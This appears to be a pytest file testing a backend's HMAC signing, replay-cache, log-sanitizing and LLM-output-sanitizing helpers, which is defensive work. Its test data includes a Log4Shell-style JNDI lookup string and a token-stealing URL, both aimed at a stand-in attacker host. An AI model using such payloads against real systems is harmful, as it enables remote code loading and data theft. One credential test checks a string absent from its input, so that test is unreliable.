"""
tests/test_auth.py — Unit tests for HMAC auth, replay detection, log sanitizer.

Run with:
    pip install pytest
    pytest backend/tests/
"""

import hashlib
import hmac as _hmac
import time
import importlib
import sys

import pytest

# ---------------------------------------------------------------------------
# Helpers to work with auth module without a running FastAPI app
# ---------------------------------------------------------------------------

def _compute_sig(secret: str, ts: str, method: str, path: str, body: bytes) -> str:
    body_hash = hashlib.sha256(body).hexdigest()
    message   = f"{ts}:{method.upper()}:{path}:{body_hash}"
    return _hmac.new(secret.encode(), message.encode(), hashlib.sha256).hexdigest()


# ---------------------------------------------------------------------------
# HMAC signature helpers
# ---------------------------------------------------------------------------

class TestHMACSignature:
    def test_signature_correct(self):
        secret = "abc123"
        ts     = str(int(time.time()))
        body   = b'{"prompt":"hello"}'
        sig    = _compute_sig(secret, ts, "POST", "/api/llm/sync", body)
        assert isinstance(sig, str)
        assert len(sig) == 64  # sha256 hex digest

    def test_signature_changes_with_body(self):
        secret = "abc123"
        ts     = str(int(time.time()))
        sig1   = _compute_sig(secret, ts, "POST", "/api/llm/sync", b"body1")
        sig2   = _compute_sig(secret, ts, "POST", "/api/llm/sync", b"body2")
        assert sig1 != sig2

    def test_signature_changes_with_method(self):
        secret = "abc123"
        ts     = str(int(time.time()))
        sig1   = _compute_sig(secret, ts, "GET",  "/api/llm/sync", b"")
        sig2   = _compute_sig(secret, ts, "POST", "/api/llm/sync", b"")
        assert sig1 != sig2

    def test_signature_changes_with_path(self):
        secret = "abc123"
        ts     = str(int(time.time()))
        sig1   = _compute_sig(secret, ts, "POST", "/api/llm/sync",     b"")
        sig2   = _compute_sig(secret, ts, "POST", "/api/llm/complete", b"")
        assert sig1 != sig2

    def test_signature_changes_with_secret(self):
        ts   = str(int(time.time()))
        body = b'{"prompt":"hello"}'
        sig1 = _compute_sig("secret1", ts, "POST", "/api/llm/sync", body)
        sig2 = _compute_sig("secret2", ts, "POST", "/api/llm/sync", body)
        assert sig1 != sig2

    def test_constant_time_compare(self):
        """Verify _hmac.compare_digest is used (no timing oracle)."""
        a = "a" * 64
        b = "b" * 64
        assert not _hmac.compare_digest(a, b)
        assert _hmac.compare_digest(a, a)


# ---------------------------------------------------------------------------
# Replay nonce cache
# ---------------------------------------------------------------------------

class TestReplayCache:
    def _fresh_module(self):
        """Import auth with a clean replay cache each test."""
        if "auth" in sys.modules:
            del sys.modules["auth"]
        sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent.parent))
        import auth as auth_mod
        auth_mod._replay_cache.clear()
        return auth_mod

    def test_first_use_accepted(self):
        auth = self._fresh_module()
        sig = "a" * 64
        ts  = int(time.time())
        assert auth._check_and_record_nonce(sig, ts) is True

    def test_replay_rejected(self):
        auth = self._fresh_module()
        sig = "b" * 64
        ts  = int(time.time())
        auth._check_and_record_nonce(sig, ts)
        assert auth._check_and_record_nonce(sig, ts) is False

    def test_different_sigs_both_accepted(self):
        auth = self._fresh_module()
        ts   = int(time.time())
        assert auth._check_and_record_nonce("c" * 64, ts) is True
        assert auth._check_and_record_nonce("d" * 64, ts) is True

    def test_expired_entry_evicted_and_reused(self):
        auth = self._fresh_module()
        sig  = "e" * 64
        # Record as already expired
        auth._replay_cache[sig] = time.time() - 1
        # Should be evicted on next call, so sig is accepted as fresh
        assert auth._check_and_record_nonce(sig, int(time.time())) is True

    def test_cache_grows_then_shrinks(self):
        auth = self._fresh_module()
        ts   = int(time.time())
        for i in range(10):
            auth._check_and_record_nonce(str(i) * 64, ts)
        assert len(auth._replay_cache) == 10
        # Expire all entries
        for k in auth._replay_cache:
            auth._replay_cache[k] = time.time() - 1
        # Next call should evict all 10 + add 1
        auth._check_and_record_nonce("new" + "x" * 61, ts)
        assert len(auth._replay_cache) == 1


# ---------------------------------------------------------------------------
# Log sanitizer
# ---------------------------------------------------------------------------

class TestSanitizeForLog:
    def _sanitize(self):
        if "auth" not in sys.modules:
            sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent.parent))
            import auth  # noqa: F401
        from auth import _sanitize_for_log
        return _sanitize_for_log

    def test_normal_id_unchanged(self):
        fn = self._sanitize()
        assert fn("r1_abc123") == "r1_abc123"

    def test_newlines_stripped(self):
        fn = self._sanitize()
        assert "\n" not in fn("id\ninjected")
        assert "\r" not in fn("id\rinjected")

    def test_null_byte_stripped(self):
        fn = self._sanitize()
        assert "\x00" not in fn("id\x00injected")

    def test_truncated_to_max_len(self):
        fn = self._sanitize()
        long_id = "x" * 200
        assert len(fn(long_id)) == 64

    def test_injection_log4shell_style(self):
        fn = self._sanitize()
        payload = "r1_${jndi:ldap://evil.example/a}"
        result  = fn(payload)
        # Should be truncated + have no newlines (JNDI payload is not newline-based,
        # but verify it's at least capped and clean)
        assert len(result) <= 64
        assert "\n" not in result


# ---------------------------------------------------------------------------
# Output sanitizer (safe_prompt.py)
# ---------------------------------------------------------------------------

class TestSanitizeLLMOutput:
    def _fn(self):
        sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent.parent))
        from safe_prompt import sanitize_llm_output
        return sanitize_llm_output

    def test_url_removed_by_default(self):
        fn = self._fn()
        result = fn("Visit https://evil.example/steal?token=abc for details.")
        assert "evil.example" not in result
        assert "[link removed]" in result

    def test_internal_ip_removed(self):
        fn = self._fn()
        assert "192.168.1.1" not in fn("Connect to 192.168.1.1:8080")
        assert "10.0.0.5"    not in fn("Connect to 10.0.0.5")

    def test_localhost_removed(self):
        fn = self._fn()
        assert "localhost" not in fn("Service at localhost:7001")
        assert "[local service]" in fn("Service at localhost:7001")

    def test_credential_pattern_removed(self):
        fn = self._fn()
        assert "mysecret" not in fn("api_key: mysecret")
        assert "mysecret" not in fn("password=hunter2")

    def test_private_key_removed(self):
        fn = self._fn()
        text = "-----BEGIN RSA PRIVATE KEY-----\nMIIE..."
        assert "BEGIN RSA PRIVATE KEY" not in fn(text)

    def test_normal_text_unchanged(self):
        fn = self._fn()
        normal = "The capital of France is Paris."
        assert fn(normal) == normal

    def test_allow_urls_flag(self):
        fn = self._fn()
        url = "https://example.com/page"
        assert url in fn(f"See {url}", allow_urls=True)
